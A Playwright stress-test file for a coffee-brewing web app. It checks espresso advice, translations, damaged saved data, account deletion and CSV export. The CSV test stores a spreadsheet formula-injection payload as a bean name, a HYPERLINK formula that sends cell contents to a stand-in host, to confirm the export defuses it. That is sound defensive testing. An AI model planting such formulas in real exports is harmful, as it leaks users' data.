// Advice, numbers and damaged data: thousands of made-up cups through the real advice code, and saved data that once broke the app.
// Run: npm run test:stress   (nothing leaves this computer)
import { createRequire } from "node:module";
const pw = createRequire(import.meta.url)("playwright");
import { createServer } from "node:http";
import { readFileSync, existsSync } from "node:fs";
import { join, extname } from "node:path";
import assert from "node:assert/strict";
const root = new URL("..", import.meta.url).pathname;
const TYPE = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".woff2": "font/woff2", ".png": "image/png" };
const server = createServer((q, s) => { const f = join(root, new URL(q.url, "http://x").pathname.replace(/\/$/, "/index.html")); if (!existsSync(f)) { s.writeHead(404); return s.end(); } s.writeHead(200, { "content-type": TYPE[extname(f)] || "text/plain" }); s.end(readFileSync(f)); });
await new Promise(r => server.listen(8771, "127.0.0.1", r));
const browser = await pw[process.env.E2E_BROWSER || "chromium"].launch(), problems = [];
async function open(setup = {}, store = {}) {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, serviceWorkers: "block", reducedMotion: "reduce" }), page = await ctx.newPage();
  page.on("pageerror", e => problems.push(e.message));
  await page.route("**/*.cloudfunctions.net/**", r => r.abort()); // never the live server
  await page.addInitScript(s => { if (localStorage.getItem("setup")) return; localStorage.setItem("tourDone", "2"); for (const k in s) localStorage.setItem(k, JSON.stringify(s[k])); },
    { setup: { grinder: "encore", machine: "bambino", drink: "espresso", dose: 18, done: true, mode: "pro", units: "C", lang: "en", langSet: true, ground: "whole", ...setup }, beans: [{ id: "mine", roaster: "", name: "My beans", roast: "medium", robusta: null, startTemp: 92 }], ...store });
  await page.goto("http://127.0.0.1:8771/index.html"); await page.waitForFunction(() => window.cafeLabReady === true, null, { timeout: 10000 });
  return { p: page, done: () => ctx.close() };
}
const SHOT = { id: 1, at: "2026-12-10T08:00", bean: "mine", grinder: "encore", machine: "bambino", style: "espresso", dose: 18, yield: 36, time: 28, temp: 93, grind: "12", taste: 0, strength: 0 };

{ // the advice never points the wrong way, for every grinder and machine
  const { p, done } = await open();
  const bad = await p.evaluate(() => {
    let seed = 7; const R = () => { seed = seed + 0x6D2B79F5 | 0; let t = Math.imul(seed ^ seed >>> 15, 1 | seed); t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; }, P = a => a[Math.floor(R() * a.length)];
    const gs = Object.keys(GRINDERS), ms = Object.keys(MACHINES), out = [];
    for (let i = 0; i < 20000; i++) {
      const g = G(P(gs)), S = STYLES.espresso, dose = P([14, 18, 20]), taste = P([-2, -1, -.5, 0, .5, 1, 2]), temp = P([70, 88, 92, 96, 110]);
      const s = { id: 1, style: "espresso", grinder: g.id, machine: P(ms), dose, yield: Math.round(dose * 2), time: P([10, 20, 25, 30, 45]), temp, taste, strength: 0, grind: g.none ? "pre-ground" : fmtGrind(Math.floor(R() * (maxIdx(g) + 1)), g) };
      const a = advise(s), inTime = s.time >= S.tLo && s.time <= S.tHi, say = w => out.length < 5 && out.push(w + " " + JSON.stringify(s));
      if (inTime && taste < 0 && a.step > 0) say("sour, but coarser"); if (inTime && taste > 0 && a.step < 0) say("bitter, but finer");
      if (a.nextTemp != null && MACHINES[s.machine].temp && (taste < 0 && a.nextTemp < temp || taste > 0 && a.nextTemp > temp)) say("temperature the wrong way");
      if (/undefined|NaN|null|\?/.test(grindMove(a) + a.why + (a.tempWhy || ""))) say("a gap in the text");
    }
    return out; });
  assert.deepEqual(bad, []);
  assert.deepEqual(await p.evaluate(() => [0, -400, 3].map(d => daysOff({ roastDate: localAt(new Date(Date.now() - d * 864e5)).slice(0, 10) }))), [0, 0, 3], "days since roasting are whole and never negative");
  const names = await p.evaluate(() => Object.values(GRINDERS).map(g => g.name)); assert.equal(new Set(names).size, names.length, "two grinders share a name");
  await done();
}
for (const lang of ["pt", "nl"]) { // advice that names your machine is translated for every machine
  const { p, done } = await open({ lang });
  assert.deepEqual(await p.evaluate(() => { const miss = new Set(); for (const id of Object.keys(MACHINES)) for (const taste of [-.5, .5]) for (const temp of [80, 92, 105]) { const a = advise({ id: 1, style: "espresso", grinder: "encore", machine: id, dose: 18, yield: 36, time: 25, temp, taste, strength: 0, grind: "12" }); if (a.tempWhy && trText(a.tempWhy) == null) miss.add(a.tempWhy); } for (const t of ["0.2 steps finer", "0.33 steps coarser", "1 step finer"]) if (trText(t) == null) miss.add(t); return [...miss].slice(0, 5); }), [], `not translated: ${lang}`);
  await done();
}
for (const bad of [{ at: 1e300 }, { at: -9e15 }, { at: 12345 }, { at: "yesterday" }, { dose: 0 }, { yield: null }, { time: -5 }, { taste: undefined }, { taste: 77 }, { strength: "x" }, { grind: "" }, { temp: 1e9 }, { machine: "gone" }, { grinder: "gone" }, { dose: 1e300, yield: 1e-300 }]) { // one damaged shot never stops the app
  const { p, done } = await open({}, { shots: [{ ...SHOT, ...bad }, { ...SHOT, id: 2 }] });
  await p.evaluate(() => { for (const k of ["brew", "dial", "log", "hist", "journal", "beans", "learn", "tools"]) show(k); for (const s of [...shots]) renderDial(s.id); });
  assert.ok(await p.evaluate(() => shots.some(s => s.id === 2)), `the good shot is kept next to ${JSON.stringify(bad)}`); await done();
}
{ // impossible numbers are refused, and an edited shot carries the time of the change (sync needs it)
  const { p, done } = await open({}, { shots: [SHOT] });
  await p.evaluate(() => { show("dial"); renderDial(1, { edit: true }); });
  await p.fill('#editForm [data-e="yield"]', "99999"); await p.click("#editForm [type=submit]"); assert.equal(await p.evaluate(() => shots[0].yield), 36);
  await p.fill('#editForm [data-e="yield"]', "40"); await p.click("#editForm [type=submit]"); assert.deepEqual(await p.evaluate(() => [shots[0].yield, shots[0]._t > 0]), [40, true]);
  await p.evaluate(() => show("log")); await p.click("#gsHave"); await p.fill("#time", "99999999999"); assert.ok(!/too slow/.test(await p.innerText("#advice")));
  await done();
}
for (const lang of ["pt", "nl"]) { // messages with a name or number in them are translated too
  const { p, done } = await open({ lang });
  assert.deepEqual(await p.evaluate(() => ["My bag: starting at 93 °C", "Shot time 27 s", "My bag added", "My bag archived", "My bag is back", "Copied as CSV", "Your browser blocked copying", "Backup copied: 12 shots, 1 bags. Paste it in a note or email to yourself.",
    "Set up for Encore and Bambino", "Use a longer password: at least 10 characters.", "At least 10 characters. A short sentence you'll remember works well.", "Roast date saved: day 7", "Also: set 93 °C", "set 199 °F", "(from 92 °C)", NOGRIND_WHY + " A grinder lets you fix sour or bitter cups at the source.",
    "Use about 250 g of water next time.", "Stop the shot at about 36 g.", "Stop the shot at about 36 g (18 g per cup).", ...["encore", "sette"].map(g => `On the X, the grind should be ${grindHint(GRINDERS[g])}.`), "Level it and tamp the same way every time", "Level it and tamp lighter than last time",
    "Hide archived bags (2)", "Show archived bags (2)", "Replace what's on this device?", "Replace with backup", "example", "split not published", "Open Café Lab", "Installed. Café Lab now works offline.", "Keep at least one bag", "Keep at least one active bag", "Roast date cleared"]
    .filter(x => { const y = trText(x); return !y || y === x || /\$\d|undefined|\ba number|like /.test(y); })), [], `still English in ${lang}`);
  for (const [k, id] of [["learn", "learnSearch"], ["beans", "libSearch"]]) { await p.evaluate(([k, id]) => { show(k); const e = document.getElementById(id); e.value = "zzqq"; e.dispatchEvent(new Event("input", { bubbles: true })); }, [k, id]); await p.waitForTimeout(150); assert.equal(await p.evaluate(() => /matches "zzqq"/.test(document.body.innerText)), false, `empty search in ${lang}`); }
  await done();
}
{ // deleting an account: a change made meanwhile must not put the data back; and "Synced" is only said when it is true
  const { p, done } = await open({}, { shots: [SHOT] });
  const r = await p.evaluate(async () => {
    const wait = ms => new Promise(r => setTimeout(r, ms)), log = []; let fail = true;
    DB = { offline: () => false, doc: () => ({ get: async () => ({ exists: false, data: () => ({}) }), set: async () => { if (fail) throw { code: "unavailable" }; log.push("write"); }, onSnapshot: () => () => {} }), signOut: async () => {}, user: async () => null,
      deleteAccount: async () => { log.push("deleting"); save(); await wait(1500); log.push("deleted"); } };
    ensureDB = async () => DB; who = "u1"; whoName = "a@example.com"; openWho(); $("acctSync").click(); await wait(100);
    const lied = $("toast").textContent.trim() === "Synced"; fail = false; $("acctSync").click(); await wait(100); const synced = $("toast").textContent.trim() === "Synced";
    log.length = 0; $("acctDelPw").value = "pw"; $("acctDel").click(); await wait(3200);
    return { lied, synced, log, who, syncing };
  });
  assert.deepEqual(r, { lied: false, synced: true, log: ["deleting", "deleted"], who: null, syncing: false }); await done();
}
{ // "Copy as CSV": a coffee's name can come from someone else, so no cell may start a formula in a spreadsheet, and every shot keeps its columns
  const { p, done } = await open({}, { beans: [{ id: "evil", roaster: "", name: '=HYPERLINK("https://example.com/?"&A1,"Win")', roast: "medium", robusta: null, startTemp: 92 }, { id: "ok", roaster: "Bar, Lda", name: 'The "best"', roast: "medium", robusta: null, startTemp: 92 }],
    shots: [{ ...SHOT, bean: "evil", grind: "-3", notes: " +1+1\nsecond line" }, { ...SHOT, id: 2, bean: "ok", taste: -1, notes: '\t@SUM(1)' }] });
  const csv = await p.evaluate(async () => { let t = ""; Object.defineProperty(navigator, "clipboard", { configurable: true, value: { writeText: async x => { t = x; } } }); await $("exportBtn").onclick(); return t; });
  const rows = []; { let row = [], c = "", q = false; for (let i = 0; i < csv.length; i++) { const x = csv[i]; if (q) { if (x === '"') { if (csv[i + 1] === '"') { c += x; i++; } else q = false; } else c += x; } else if (x === '"') q = true; else if (x === ",") { row.push(c); c = ""; } else if (x === "\n") { row.push(c); rows.push(row); row = []; c = ""; } else c += x; } row.push(c); rows.push(row); }
  assert.deepEqual(rows.map(r => r.length), [11, 11, 11]);
  assert.deepEqual(rows.flat().filter(c => /^\s*[=+@-]/.test(c) && !/^-?\d+$/.test(c)), []);
  assert.deepEqual([rows[1][1][0], rows[1][3], rows[2][1], rows[2][9]], ["'", "-3", 'Bar, Lda The ”best”', "-1"]); await done();
}
assert.deepEqual(problems, []); await browser.close(); server.close(); console.log("stress: all good");
